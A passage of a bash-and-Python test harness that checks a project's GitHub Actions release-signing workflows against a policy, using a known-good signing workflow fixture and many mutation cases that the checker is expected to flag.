            called.add((rel, e["name"]))
            if pv: bad.append("AC1: %s signs provenance (%s: %s); only the jobs %s of release.yml may" % (rel, e["name"], line[:80], ", ".join(SIGN_JOBS)))
            elif e["name"] not in allowed.get(rel, set()): bad.append("AC1: %s calls %r, which is not listed with a reason in chain-signers.json" % (rel, e["name"]))
    # rc-2 signing review R5: a listed signer must be one the tree can use: its file exists, and a file this judge reads makes that call
    # (a pre-authorisation of a signer that must never return is the opposite of the allowlist)
    for rel, tools in sorted(allowed.items()):
        # a row must name a file this judge READS, spelled the one way it keys it (a workflow by its bare
        # name, any other judged file by its path from the root). A path alias, a directory, a file the judge
        # never reads (not YAML, or stage-sign.yml itself) or a
        # different case on a case-insensitive disk would otherwise skip the unused-row check below (Codex astra on #638)
        rs = str(rel)
        if rs not in judged:
            bad.append("AC1: chain-signers.json lists %s, which is not a file this judge reads (a workflow is named by its bare name, any other file by its path from the root; remove the row)" % rel); continue
        if rel in judged:
            bad += ["AC1: chain-signers.json lists %r for %s, but that file makes no such call (remove the row)" % (t, rel) for t in sorted(tools, key=str) if (rel, t) not in called]

def stage_grammars(base, files, rows, envn, bad):
    """001-AC1: "every chain job of release.yml is judged over a closed set of keys" (keys, env names, uses, run lines). Returns what each stage runs.
    The one release file is release.yml. A fixture tree may keep its chain-job fixtures in stage-*.yml files (the real tree has none: AC1 below refuses one):
    their jobs are judged as chain jobs of release.yml, the file the grammar knows."""
    ran = {}
    docs, fixture_jobs, fixture_keys, path = {}, {}, {}, None
    for f in files:
        rel = os.path.basename(f)
        if rel != "release.yml" and not rel.startswith("stage-"): continue
        try: d = yload(open(f).read()) or {}
        except Exception as e: bad.append("AC1: %s does not parse (%s)" % (rel, e)); continue
        if rel == "release.yml": docs[rel], path = d, os.path.relpath(f, base)
        else: fixture_jobs.update(d.get("jobs") or {}); fixture_keys.update({k: v for k, v in d.items() if k != "jobs"})
    if fixture_jobs and "release.yml" not in docs:
        docs["release.yml"], path = {"jobs": {}}, ".github/workflows/release.yml"
    for rel, d in docs.items():
        d = dict(fixture_keys, **dict(d, jobs=dict(d.get("jobs") or {}, **fixture_jobs)))
        e, r = _cts.stage_grammar(rel, d, rows, envn, path)
        bad += ["AC1 grammar: " + x for x in e]
        ran[rel] = set(r)
    return ran

def listed_scripts(base, rows, ran, bad):
    """001-AC1: "a listed script is scanned as raw text ... and signs only as its signs value says; a script whose signs value is provenance
    is run by the sign jobs of release.yml alone, never by a stage file" (and only bin/chain-verify.py may have that row)."""
    def closure(paths):
        seen, todo = set(), list(paths)
        while todo:
            p = todo.pop()
            if p in seen or p not in rows: continue
            seen.add(p); todo += list(rows[p].get("runs") or [])
        return seen
    reach = {rel: closure(p) for rel, p in ran.items()}
    for p, row in sorted(rows.items()):
        text = _cts.read_script(os.path.join(base, p))
        bad += ["AC1: " + x for x in _cts.scan_script(p, text, row, rows, base)]
        signs = row.get("signs", False)
        for e, pv, line in signer_calls(text, False):      # raw text: a signer name in a comment, quote or heredoc counts
            if pv and signs != "provenance": bad.append("AC1: %s signs provenance (%s) but its row says signs=%r" % (p, e["name"], signs))
            elif not pv and not signs: bad.append("AC1: %s calls %s but its row says it signs nothing" % (p, e["name"]))
        if signs == "provenance" and not row.get("sign_subcommand"):
            for rel, rs in reach.items():
                if p in rs: bad.append("AC1: %s signs provenance but %s runs it (only the sign jobs of release.yml may)" % (p, rel))
        if signs == "provenance" and p != "bin/chain-verify.py": bad.append("AC1: %s has signs: provenance; only bin/chain-verify.py may" % p)

def judge_tree(base):
    """REQ-CHAIN-001-AC1 over a tree, one function per clause, plus the closed lists that keep the rule from being a text scan:
    the listed build configuration (build-config-files.json), the jobs that may hold
    id-token: write (id-token-jobs.json), the signer table with chain-signers.json, and the stage grammar over chain-scripts.json."""
    bad = []
    bad_utf8 = _cts.non_utf8_yaml(base)         # final batch R-f: a file that is not UTF-8 is named and the judge stops (never a traceback)
    if bad_utf8: return ["AC1: %s is not valid UTF-8 (it cannot be read, so it cannot be judged)" % x for x in bad_utf8]
    wfdir = os.path.join(base, ".github/workflows")
    files = sorted(glob.glob(wfdir + "/*.yml") + glob.glob(wfdir + "/*.yaml"))
    only_new_workflow(files, bad)
    direct_signers(base, files, listed_signers(base, bad), bad)
    build_config(base, bad)
    stdlib_shadows(base, bad)
    compiled_code(base, bad)
    merge_keys(base, files, bad)
    id_token_jobs(base, files, bad)
    rows, errs, envn = _cts.load_scripts(base)
    bad += ["AC1: " + e for e in errs]
    listed_scripts(base, rows, stage_grammars(base, files, rows, envn, bad), bad)
    return bad

SIGN_GUARD = "inputs.mode!='snapshot'&&github.event_name=='push'&&startsWith(github.ref,'refs/tags/v')&&startsWith(github.workflow_ref,format('{0}/.github/workflows/release.yml@',github.repository))"
GUARDED = {"sign": SIGN_GUARD, "sign-check": SIGN_GUARD, "release": SIGN_GUARD}
def judge_calls(root):
    """REQ-CHAIN-003-AC5 (the release is the one file release.yml; owner rule workflow-grouped-by-purpose, Nov 13): no workflow file other than
    main-candidate-rescan.yml (v0.4 part 2: scan.yml, the other caller, is gone) calls release.yml, each only with `with: mode: snapshot`; no workflow calls a stage-*.yml file (by local path or by repository path and digest);
    and each of sign and sign-check carries the guard S that skips it in snapshot mode and under workflow_call (a called release.yml's token names the caller's file,
    so the guard, not the file name, keeps every sign job out of a caller's run); release carries the same guard S
    (final tags only). One finding per job."""
    bad = []
    wd = os.path.join(root, ".github/workflows")
    for fn in sorted(os.listdir(wd)):
        if not fn.endswith((".yml", ".yaml")): continue
        try: d = yload(open(os.path.join(wd, fn)).read()) or {}
        except Exception as e: bad.append("AC5: %s does not parse (%s)" % (fn, e)); continue
        for jn, j in (d.get("jobs") or {}).items():
            refs = [str(j.get("uses", ""))] + [str(s.get("uses", "")) for s in (j.get("steps") or [])]
            for r in refs:
                if re.search(r"\.github/workflows/stage-[^@\s]*\.ya?ml", r):
                    bad.append("AC5: %s job %s calls %s; no stage-*.yml file exists" % (fn, jn, r))
                if re.search(r"\.github/workflows/release\.ya?ml", r):
                    if fn != "main-candidate-rescan.yml":
                        bad.append("AC5: %s job %s calls %s; only main-candidate-rescan.yml may call release.yml" % (fn, jn, r))
                    elif (j.get("with") or {}) != {"mode": "snapshot"}:
                        bad.append("AC5: %s job %s calls release.yml with %s; only with mode snapshot" % (fn, jn, j.get("with")))
        if fn == "release.yml":
            for jn, want in GUARDED.items():
                cond = re.sub(r"\s+", "", str((d.get("jobs") or {}).get(jn, {}).get("if", "")).replace("${{", "").replace("}}", ""))
                if cond != want:
                    bad.append("AC5: release.yml job %s does not carry the guard that skips it in snapshot mode and under workflow_call" % jn)
    return bad

def run(which, arg):
    """One judgement: (status, stdout text, stderr text), exactly what one `python3 judge.py WHICH ARG` prints."""
    bad = {"sign": judge_sign, "build": judge_build, "tree": judge_tree, "calls": judge_calls}[which](arg)
    ids = list(dict.fromkeys(bad))
    err = ""
    if ids and os.environ.get("CHAIN_FINDINGS") == "1":      # output only: the structured ids the known-red judge compares (bin/chain-known-red.py); nothing else changes
        err = "FINDINGS-JSON " + json.dumps(ids) + "\n"
    return (1 if bad else 0), ("; ".join(ids) or "ok") + "\n", err

def gen(d):
    """The fixture writer of the tree cases (a second request kind of the persistent judge): rewrites
    D/.github/policy/chain-scripts.json (moved verbatim from the shell function gen)."""
    out = []
    for r in json.load(open(d + "/.spec.json")):
        r = dict(r)
        out.append(r)
    doc = {"env_names": ["DIGESTS", "RECORDS", "V", "X1"], "scripts": out}
    if os.path.exists(d + "/.ambient.json"):
        doc["ambient_env"] = json.load(open(d + "/.ambient.json"))      # PR 1b: the closed ambient_env list
        if not os.environ.get("AMBIENT_RAW"):     # round 4 (4): file and job are required; said once, here
            for e in (doc["ambient_env"] if isinstance(doc["ambient_env"], list) else []):
                if isinstance(e, dict):
                    e.setdefault("file", ".github/workflows/release.yml"); e.setdefault("job", "j")
    if os.path.exists(d + "/.envnames.json"): doc["env_names"] = json.load(open(d + "/.envnames.json"))
    if os.path.exists(d + "/.pinned.json"):      # PR 1b round 1: reviewed pinned steps
        doc["pinned_steps"] = json.load(open(d + "/.pinned.json"))
    json.dump(doc, open(d + "/.github/policy/chain-scripts.json", "w"))

# The persistent judge (`judge.py serve`): the shell starts ONE process and sends it one request per line, fields
# separated by the unit separator (\037): KIND, ARG, then the five environment values the judgements read
# (CHAIN_ALLOWED, CHAIN_ROOT, SINK_ARTIFACT_RX, CHAIN_FINDINGS, AMBIENT_RAW) exactly as the shell has them at that call,
# or \001 for "not set". Each reply is one NUL-ended record: status, stdout text, stderr text, separated by \037. What
# persists between requests is the signer table and the code, nothing else: before the first request the server copies
# every module-level dict, list and set (of this file and of the signer helper) and compares them after every request; a
# change is a state leak between cases, and the server answers with it and stops (the client prints a FAIL line).
ENVS = ("CHAIN_ALLOWED", "CHAIN_ROOT", "SINK_ARTIFACT_RX", "CHAIN_FINDINGS", "AMBIENT_RAW")
def _tables():
    import copy
    out = {}
    for mod in (sys.modules[__name__], _cts):
        for k, v in vars(mod).items():
            if isinstance(v, (dict, list, set)) and not k.startswith("__"): out[(mod.__name__, k)] = copy.deepcopy(v)
    return out

def serve():
    import traceback
    base = _tables()
    for line in sys.stdin:
        f = line.rstrip("\n").split("\037")
        kind, arg, vals = f[0], f[1], f[2:]
        for name, val in zip(ENVS, vals):
            if val == "\001": os.environ.pop(name, None)
            else: os.environ[name] = val
        out, err, rc = "", "", 0
        try:
            if kind == "gen": gen(arg)
            else: rc, out, err = run(kind, arg)
        except Exception:
            rc, out, err = 1, "", traceback.format_exc()
        now = _tables()
        leaked = sorted(k[0] + "." + k[1] for k in base if now.get(k) != base[k])
        if leaked:
            sys.stdout.write("70\037\037judge state leaked between cases: " + ", ".join(leaked) + "\0")
            sys.stdout.flush(); sys.exit(70)
        sys.stdout.write("%d\037%s\037%s\0" % (rc, out, err)); sys.stdout.flush()

if __name__ == "__main__":
    if sys.argv[1] == "serve": serve(); sys.exit(0)
    which, arg = sys.argv[1], sys.argv[2]
    rc, out, err = run(which, arg)
    sys.stderr.write(err); sys.stdout.write(out); sys.exit(rc)
PY
export CHAIN_SIGNER_TABLE="$root/bin/chain-test-signers.json" CHAIN_ROOT="$root"
# One persistent judge process (judge.py serve) answers every judgement: python starts and the signer table load once.
# judge KIND ARG prints what `python3 judge.py KIND ARG` printed (stdout, stderr) and returns its status; a dead or
# silent server leaves a marker the final summary fails on.
coproc JUDGE { python3 "$work/judge.py" serve; }
trap 'kill "$JUDGE_PID" 2> /dev/null; rm -rf "$work"' EXIT
judge() {
  local rec rc o e v=() n
  for n in CHAIN_ALLOWED CHAIN_ROOT SINK_ARTIFACT_RX CHAIN_FINDINGS AMBIENT_RAW; do
    if [ -n "${!n+x}" ]; then v+=("${!n}"); else v+=($'\001'); fi
  done
  printf '%s\037%s\037%s\037%s\037%s\037%s\037%s\n' "$1" "$2" "${v[@]}" >&"${JUDGE[1]}" 2> /dev/null \
    || { : > "$work/judge-dead"; echo "judge: the persistent judge is gone" >&2; return 70; }
  IFS= read -r -d '' -t 900 -u "${JUDGE[0]}" rec \
    || { : > "$work/judge-dead"; echo "judge: the persistent judge died or did not answer" >&2; return 70; }
  rc=${rec%%$'\037'*}; rec=${rec#*$'\037'}; o=${rec%%$'\037'*}; e=${rec#*$'\037'}
  [ "$rc" != 70 ] || : > "$work/judge-dead"
  printf '%s' "$e" >&2; printf '%s' "$o"; return "$rc"
}
expect() { # expect ok|caught LABEL judge ARG
  local out rc=0
  out=$(judge "$3" "$4") || rc=$?
  if [ "$rc" = 70 ]; then failn=$((failn + 1)); echo "FAIL $2: the persistent judge is gone"
  elif [ "$1" = ok ] && [ "$rc" = 0 ]; then pass=$((pass + 1)); echo "ok   $2"
  elif [ "$1" = caught ] && [ "$rc" != 0 ]; then pass=$((pass + 1)); echo "ok   $2 (caught: ${out:0:160})"
  else failn=$((failn + 1)); echo "FAIL $2 -> ${out:0:500}"; fi
}
sha=$(printf 'a%.0s' $(seq 40))
printf '{"actions":["actions/checkout@%s","actions/download-artifact@%s","actions/upload-artifact@%s"]}\n' "$sha" "$sha" "$sha" > "$work/allowed.json"
export CHAIN_ALLOWED="$work/allowed.json"
good="$work/good.yml"
cat > "$good" <<EOF
name: 'Stage: sign'
on:
  workflow_call:
    inputs:
      digests:
        description: 'JSON of the digests Build produced'
        required: true
        type: string
      stage:
        description: 'build or rebuild: which records this call signs'
        required: true
        type: string
      records:
        description: 'the Rebuild record digests'
        required: false
        type: string
        default: ''
permissions:
  contents: read
jobs:
  sign:
    if: \${{ inputs.stage == 'build' }}
    runs-on: ubuntu-24.04
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@$sha # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/download-artifact@$sha # v8
        with:
          name: witness-build
          path: witness-build
      - uses: actions/download-artifact@$sha # v8
        with:
          name: digests
          path: witness-build
      - uses: actions/download-artifact@$sha # v8
        with:
          name: items
          path: witness-build
      - uses: actions/download-artifact@$sha # v8
        with:
          name: witness-apk-ubuntu-24.04
          path: witness-apk-ubuntu-24.04
      - uses: actions/download-artifact@$sha # v8
        with:
          name: witness-apk-ubuntu-24.04-arm
          path: witness-apk-ubuntu-24.04-arm
      - uses: actions/download-artifact@$sha # v8
        with:
          name: images
          path: artifacts/witness-build/out
      - uses: actions/download-artifact@$sha # v8
        with:
          name: dist
          path: artifacts/witness-build/dist
      - uses: actions/download-artifact@$sha # v8
        with:
          name: apk-ubuntu-24.04
          path: artifacts/witness-apk-ubuntu-24.04/out
      - uses: actions/download-artifact@$sha # v8
        with:
          name: apk-ubuntu-24.04-arm
          path: artifacts/witness-apk-ubuntu-24.04-arm/out
      - name: install the aws CLI (pinned by checksum)
        run: bash bin/install-scanner.sh aws-cli
      - name: write the digest list to a file
        env:
          DIGESTS: \${{ inputs.digests }}
        run: printf '%s' "\$DIGESTS" > digests.json
      - name: check Build's records against the artifacts, then sign them
        run: env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL python3 -I -B bin/chain-verify.py sign-records --stage build --template .github/policy/release-policy.template.json --digests digests.json --artifacts-dir artifacts --out staged --record-dir witness-build --record-dir witness-apk-ubuntu-24.04 --record-dir witness-apk-ubuntu-24.04-arm
      - name: sign the staged records and check each signed one
        env:
          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing
          AWS_REGION: us-east-1
          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing
        run: bash bin/witness-sign-staged.sh staged signed
      - name: check Build's record, compare the digests, then sign the provenance
        env:
          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing
          AWS_REGION: us-east-1
          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing
        run: bash bin/with-aws-token.sh sign --check --digests digests.json --items witness-build/items.json --build-record signed/witness-build/build-collection.json --template .github/policy/release-policy.template.json --out provenance
      - uses: actions/upload-artifact@$sha # v7
        with:
          name: provenance
          path: provenance
      - uses: actions/upload-artifact@$sha # v7
        with:
          name: signed-witness-build
          path: signed/witness-build
      - uses: actions/upload-artifact@$sha # v7
        with:
          name: signed-witness-apk-ubuntu-24.04
          path: signed/witness-apk-ubuntu-24.04
      - uses: actions/upload-artifact@$sha # v7
        with:
          name: signed-witness-apk-ubuntu-24.04-arm
          path: signed/witness-apk-ubuntu-24.04-arm
  sign-rebuild:
    if: \${{ inputs.stage == 'rebuild' }}
    runs-on: ubuntu-24.04
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@$sha # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/download-artifact@$sha # v8
        with:
          name: witness-rapk-ubuntu-24.04
          path: witness-rapk-ubuntu-24.04
      - uses: actions/download-artifact@$sha # v8
        with:
          name: witness-rapk-ubuntu-24.04-arm
          path: witness-rapk-ubuntu-24.04-arm
      - uses: actions/download-artifact@$sha # v8
        with:
          name: witness-rebuild
          path: witness-rebuild
      - name: install the aws CLI (pinned by checksum)
        run: bash bin/install-scanner.sh aws-cli
      - name: write the digest list to a file
        env:
          DIGESTS: \${{ inputs.digests }}
        run: printf '%s' "\$DIGESTS" > digests.json
      - name: write the record digests to a file
        env:
          RECORDS: \${{ inputs.records }}
        run: printf '%s' "\$RECORDS" > rebuild-records.json
      - name: check Rebuild's records, then sign them
        run: env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL python3 -I -B bin/chain-verify.py sign-records --stage rebuild --template .github/policy/release-policy.template.json --digests digests.json --expect-digests rebuild-records.json --out staged --record-dir witness-rapk-ubuntu-24.04 --record-dir witness-rapk-ubuntu-24.04-arm --record-dir witness-rebuild
      - name: sign the staged records and check each signed one
        env:
          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing
          AWS_REGION: us-east-1
          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing
        run: bash bin/witness-sign-staged.sh staged signed
      - uses: actions/upload-artifact@$sha # v7
        with:
          name: signed-witness-rapk-ubuntu-24.04
          path: signed/witness-rapk-ubuntu-24.04
      - uses: actions/upload-artifact@$sha # v7
        with:
          name: signed-witness-rapk-ubuntu-24.04-arm
          path: signed/witness-rapk-ubuntu-24.04-arm
      - uses: actions/upload-artifact@$sha # v7
        with:
          name: signed-witness-rebuild
          path: signed/witness-rebuild
  sign-check:
    if: \${{ inputs.stage == 'check' }}
    runs-on: ubuntu-24.04
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@$sha # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/download-artifact@$sha # v8
        with:
          name: witness-check-ubuntu-24.04
          path: rec-check/ubuntu-24.04
      - uses: actions/download-artifact@$sha # v8
        with:
          name: witness-check-ubuntu-24.04-arm
          path: rec-check/ubuntu-24.04-arm
      - uses: actions/download-artifact@$sha # v8
        with:
          name: check-results-ubuntu-24.04
          path: artifacts/check-results-ubuntu-24.04
      - uses: actions/download-artifact@$sha # v8
        with:
          name: check-results-ubuntu-24.04-arm
          path: artifacts/check-results-ubuntu-24.04-arm
      - uses: actions/download-artifact@$sha # v8
        with:
          name: check-records-ubuntu-24.04
          path: rec-digests/ubuntu-24.04
      - uses: actions/download-artifact@$sha # v8
        with:
          name: check-records-ubuntu-24.04-arm
          path: rec-digests/ubuntu-24.04-arm
      - uses: actions/download-artifact@$sha # v8
        with:
          name: digests
          path: witness-build
      - uses: actions/download-artifact@$sha # v8
        with:
          name: items
          path: witness-build
      - uses: actions/download-artifact@$sha # v8
        with:
          name: images
          path: images
      - uses: actions/download-artifact@$sha # v8
        with:
          name: dist
          path: dist
      - uses: actions/download-artifact@$sha # v8
        with:
          name: apk-ubuntu-24.04
          path: apks/ubuntu-24.04
      - uses: actions/download-artifact@$sha # v8
        with:
          name: apk-ubuntu-24.04-arm
          path: apks/ubuntu-24.04-arm
      - uses: actions/download-artifact@$sha # v8
        with:
          name: check-results-ubuntu-24.04
          path: check-results/ubuntu-24.04
      - name: install the aws CLI (pinned by checksum)
        run: bash bin/install-scanner.sh aws-cli
      - name: write the digest list to a file
        env:
          DIGESTS: \${{ inputs.digests }}
        run: printf '%s' "\$DIGESTS" > digests.json
      - name: check Check's records against the results, then sign them
        run: env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL python3 -I -B bin/chain-verify.py sign-records --stage check --template .github/policy/release-policy.template.json --digests digests.json --expect-digests rec-digests/ubuntu-24.04/check-records.json --expect-digests rec-digests/ubuntu-24.04-arm/check-records.json --artifacts-dir artifacts --out staged --record-dir rec-check/ubuntu-24.04/witness-scanners --record-dir rec-check/ubuntu-24.04/witness-acceptance --record-dir rec-check/ubuntu-24.04/witness-runtime --record-dir rec-check/ubuntu-24.04-arm/witness-scanners --record-dir rec-check/ubuntu-24.04-arm/witness-acceptance --record-dir rec-check/ubuntu-24.04-arm/witness-runtime
      - name: sign the staged records of ubuntu-24.04 and check each signed one
        env:
          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing
          AWS_REGION: us-east-1
          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing
        run: bash bin/witness-sign-staged.sh staged/ubuntu-24.04 signed/ubuntu-24.04
      - name: sign the staged records of ubuntu-24.04-arm and check each signed one
        env:
          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing
          AWS_REGION: us-east-1
          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing
        run: bash bin/witness-sign-staged.sh staged/ubuntu-24.04-arm signed/ubuntu-24.04-arm
      - name: sign the release files
        env:
          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing
          AWS_REGION: us-east-1
          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing
        run: bash bin/release-signatures.sh
      - uses: actions/upload-artifact@$sha # v7
        with:
          name: signed-witness-check-ubuntu-24.04
          path: signed/ubuntu-24.04
      - uses: actions/upload-artifact@$sha # v7
        with:
          name: signed-witness-check-ubuntu-24.04-arm
          path: signed/ubuntu-24.04-arm
      - uses: actions/upload-artifact@$sha # v7
        with:
          name: release-signed
          path: release-signed
EOF
# mutate LABEL  python-regex  replacement : writes $work/LABEL.yml, or counts a FAILURE if the mutation did not apply
mutate() {
  python3 - "$good" "$work/$(printf '%s' "$1" | tr -c 'A-Za-z0-9' _).yml" "$2" "$3" <<'PY' || { failn=$((failn + 1)); echo "FAIL mutation $1 did not apply to the fixture"; return 1; }
import re, sys
t = open(sys.argv[1], encoding="utf-8").read()
rep = sys.argv[4].replace("\\n", "\n").replace("\\t", "\t")
n = re.sub(sys.argv[3], (lambda m: m.expand(rep)) if re.search(r"\\[1-9]", rep) else (lambda m: rep), t, count=1, flags=re.S)      # \1 in the replacement is the pattern's group
if n == t: sys.exit(1)
open(sys.argv[2], "w", encoding="utf-8").write(n)
PY
}
caught() { # LABEL regex replacement
  if mutate "$1" "$2" "$3"; then expect caught "$1" sign "$work/$(printf '%s' "$1" | tr -c 'A-Za-z0-9' _).yml"; fi
}
SIGNLINE='run: bash bin/with-aws-token.sh sign --check --digests digests.json --items witness-build/items.json --build-record signed/witness-build/build-collection.json --template .github/policy/release-policy.template.json --out provenance'
expect ok "fixture: known-good Sign passes the judge" sign "$good"
caught "F11 a digest-shaped download-artifact pin that is not on the allowed-actions list" 'download-artifact@a{40}' "download-artifact@$(printf 'b%.0s' $(seq 40))"
caught "F1 Sign no longer downloads Build's digest list into witness-build" 'name: digests\n          path: witness-build' 'name: dist\n          path: witness-build'
caught "REL-011 the Check call drops the arm runner's record digests list" ' --expect-digests rec-digests/ubuntu-24.04-arm/check-records.json' ''
caught "REL-011 the Check call drops the amd64 runner's record digests list" ' --expect-digests rec-digests/ubuntu-24.04/check-records.json' ''
caught "REL-011 the Check call reads the arm runner's digests from the amd64 runner's list" '--expect-digests rec-digests/ubuntu-24.04-arm/check-records.json' '--expect-digests rec-digests/ubuntu-24.04/check-records.json'
caught "REL-011 the Check call drops a record folder" ' --record-dir rec-check/ubuntu-24.04-arm/witness-runtime' ''
caught "REL-011 the Check call takes a record folder from the other runner's tree" '--record-dir rec-check/ubuntu-24.04-arm/witness-runtime' '--record-dir rec-check/ubuntu-24.04/witness-runtime'
caught "REL-011 the Check call names an arm64 record folder (Check has no arm64 record)" ' --record-dir rec-check/ubuntu-24.04-arm/witness-runtime' ' --record-dir rec-check/ubuntu-24.04-arm/witness-arm64'
caught "REL-011 the Check call checks no artifacts" ' --artifacts-dir artifacts' ''
caught "REL-011 sign-check does not receive the amd64 runner's check results" 'name: check-results-ubuntu-24.04\n          path: artifacts/check-results-ubuntu-24.04\n' 'name: dist\n          path: artifacts/check-results-ubuntu-24.04\n'
caught "REL-011 sign-check does not receive the arm runner's check results" 'name: check-results-ubuntu-24.04-arm\n          path: artifacts/check-results-ubuntu-24.04-arm' 'name: dist\n          path: artifacts/check-results-ubuntu-24.04-arm'
caught "REL-011 sign-check receives one runner's results into the other's folder" 'name: check-results-ubuntu-24.04-arm\n          path: artifacts/check-results-ubuntu-24.04-arm' 'name: check-results-ubuntu-24.04-arm\n          path: artifacts/check-results-ubuntu-24.04'
caught "REL-011 sign-check receives no list of the arm runner's records" 'name: check-records-ubuntu-24.04-arm\n          path: rec-digests/ubuntu-24.04-arm' 'name: dist\n          path: rec-digests/ubuntu-24.04-arm'
caught "REL-011 sign-check receives an arm64 record artifact" 'name: witness-check-ubuntu-24.04-arm\n          path: rec-check/ubuntu-24.04-arm' 'name: witness-check-arm64\n          path: rec-check/ubuntu-24.04-arm'
caught "REL-011 sign-check also downloads the images" 'name: check-results-ubuntu-24.04-arm\n          path: artifacts/check-results-ubuntu-24.04-arm\n' "name: check-results-ubuntu-24.04-arm\n          path: artifacts/check-results-ubuntu-24.04-arm\n      - uses: actions/download-artifact@$sha # v8\n        with:\n          name: images\n          path: artifacts/images\n"
caught "REL-011 sign-check uploads the unsigned records" 'name: signed-witness-check-ubuntu-24.04\n          path: signed/ubuntu-24.04\n' 'name: signed-witness-check-ubuntu-24.04\n          path: rec-check/ubuntu-24.04\n'
caught "REL-011 sign-check uploads one runner's signed tree under the other's name" 'name: signed-witness-check-ubuntu-24.04-arm\n          path: signed/ubuntu-24.04-arm' 'name: signed-witness-check-ubuntu-24.04-arm\n          path: signed/ubuntu-24.04'
caught "REL-011 sign-check uploads an extra directory" 'path: signed/ubuntu-24.04-arm\n' 'path: signed/ubuntu-24.04-arm\n            artifacts\n'
caught "REL-011 sign-check signs only one runner's tree (the arm runner's signing step is gone)" '      - name: sign the staged records of ubuntu-24.04-arm and check each signed one\n.*?        run: bash bin/witness-sign-staged.sh staged/ubuntu-24.04-arm signed/ubuntu-24.04-arm\n' ''
caught "REL-011 sign-check signs the arm runner's staged tree into the amd64 runner's folder" 'staged/ubuntu-24.04-arm signed/ubuntu-24.04-arm' 'staged/ubuntu-24.04-arm signed/ubuntu-24.04'
caught "REL-011 sign-check signs the whole staged root (no tree is per runner)" 'bash bin/witness-sign-staged.sh staged/ubuntu-24.04 signed/ubuntu-24.04' 'bash bin/witness-sign-staged.sh staged signed'
caught "REL-011 sign-check without the stage if" "if: \\\${{ inputs.stage == 'check' }}" "if: \\\${{ inputs.stage != 'build' }}"
caught "REL-011 sign-check takes a records input (Check's lists come as artifacts)" "      - name: check Check's records against the results, then sign them\n" '      - name: write the check job record digests to a file\n        env:\n          RECORDS: ${{ inputs.records }}\n        run: printf '"'"'%s'"'"' "$RECORDS" > check-records.json\n      - name: check Check'"'"'s records against the results, then sign them\n'
caught "REL-011 sign-check holds a write permission beyond id-token" '(  sign-check:.*?permissions:\n      contents: read\n      id-token: write)' '\1\n      packages: write'
caught "R2 the Rebuild call drops the expected record digests" ' --expect-digests rebuild-records.json' ''
caught "R2 the Rebuild records step reads the digests from another file" '--expect-digests rebuild-records.json' '--expect-digests digests.json'
caught "ROW2 an extra artifact of the apk record folder under another name" 'name: signed-witness-apk-ubuntu-24.04-arm\n          path: signed/witness-apk-ubuntu-24.04-arm' 'name: signed-witness-apk-ubuntu-24.04-arm\n          path: signed/witness-apk-ubuntu-24.04-arm\n      - uses: actions/upload-artifact@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa # v7\n        with:\n          name: signed-witness-apk-evil\n          path: signed/witness-apk-ubuntu-24.04'
caught "ROW2 Sign does not upload the amd64 signed Build apk record" '      - uses: actions/upload-artifact@a{40} # v7\n        with:\n          name: signed-witness-apk-ubuntu-24.04\n          path: signed/witness-apk-ubuntu-24.04\n' ''
caught "ROW2 Sign does not upload the arm64 signed Build apk record" '      - uses: actions/upload-artifact@a{40} # v7\n        with:\n          name: signed-witness-apk-ubuntu-24.04-arm\n          path: signed/witness-apk-ubuntu-24.04-arm\n' ''
caught "ROW2 the amd64 signed apk record is uploaded from the unsigned folder" 'name: signed-witness-apk-ubuntu-24.04\n          path: signed/witness-apk-ubuntu-24.04' 'name: signed-witness-apk-ubuntu-24.04\n          path: witness-apk-ubuntu-24.04'
caught "ROW2 both apk records in one artifact" 'name: signed-witness-apk-ubuntu-24.04\n          path: signed/witness-apk-ubuntu-24.04' 'name: signed-witness-apk-ubuntu-24.04\n          path: |-\n            signed/witness-apk-ubuntu-24.04\n            signed/witness-apk-ubuntu-24.04-arm'
caught "ROW2 the sign job gains a write permission for the apk record uploads" '(  sign:.*?permissions:\n      contents: read\n      id-token: write)' '\1\n      actions: write'
caught "AC1 self-hosted runner" 'ubuntu-24.04' 'self-hosted'
caught "AC1 extra trigger" 'workflow_call:' 'push:\n  workflow_call:'
caught "AC1 second job" '    steps:' '    steps: []\n  other:\n    runs-on: ubuntu-24.04\n    steps:'
# ---- the Witness move (owner Oct 22 2026): Sign signs the building jobs' records in two jobs of this one file (one identity); Rebuild's records in a job that receives no Rebuild apk or image ----
caught "WIT3 a third job" '  sign-rebuild:' '  third:\n    runs-on: ubuntu-24.04\n    steps: []\n  sign-rebuild:'
caught "WIT3 the Rebuild signing job is gone" '  sign-rebuild:.*\Z' ''
caught "WIT3 sign-rebuild downloads a Rebuild apk (the signer never receives Rebuild's apks)" '          name: witness-rebuild\n          path: witness-rebuild' '          name: rapk-ubuntu-24.04\n          path: witness-rebuild'
caught "WIT3 sign-rebuild downloads the images" '(  sign-rebuild:.*?)name: witness-rebuild' '\1name: images'
caught "WIT3 sign downloads a Rebuild record" 'name: apk-ubuntu-24.04-arm\n          path: artifacts/witness-apk-ubuntu-24.04-arm/out' 'name: witness-rapk-ubuntu-24.04-arm\n          path: artifacts/witness-apk-ubuntu-24.04-arm/out'
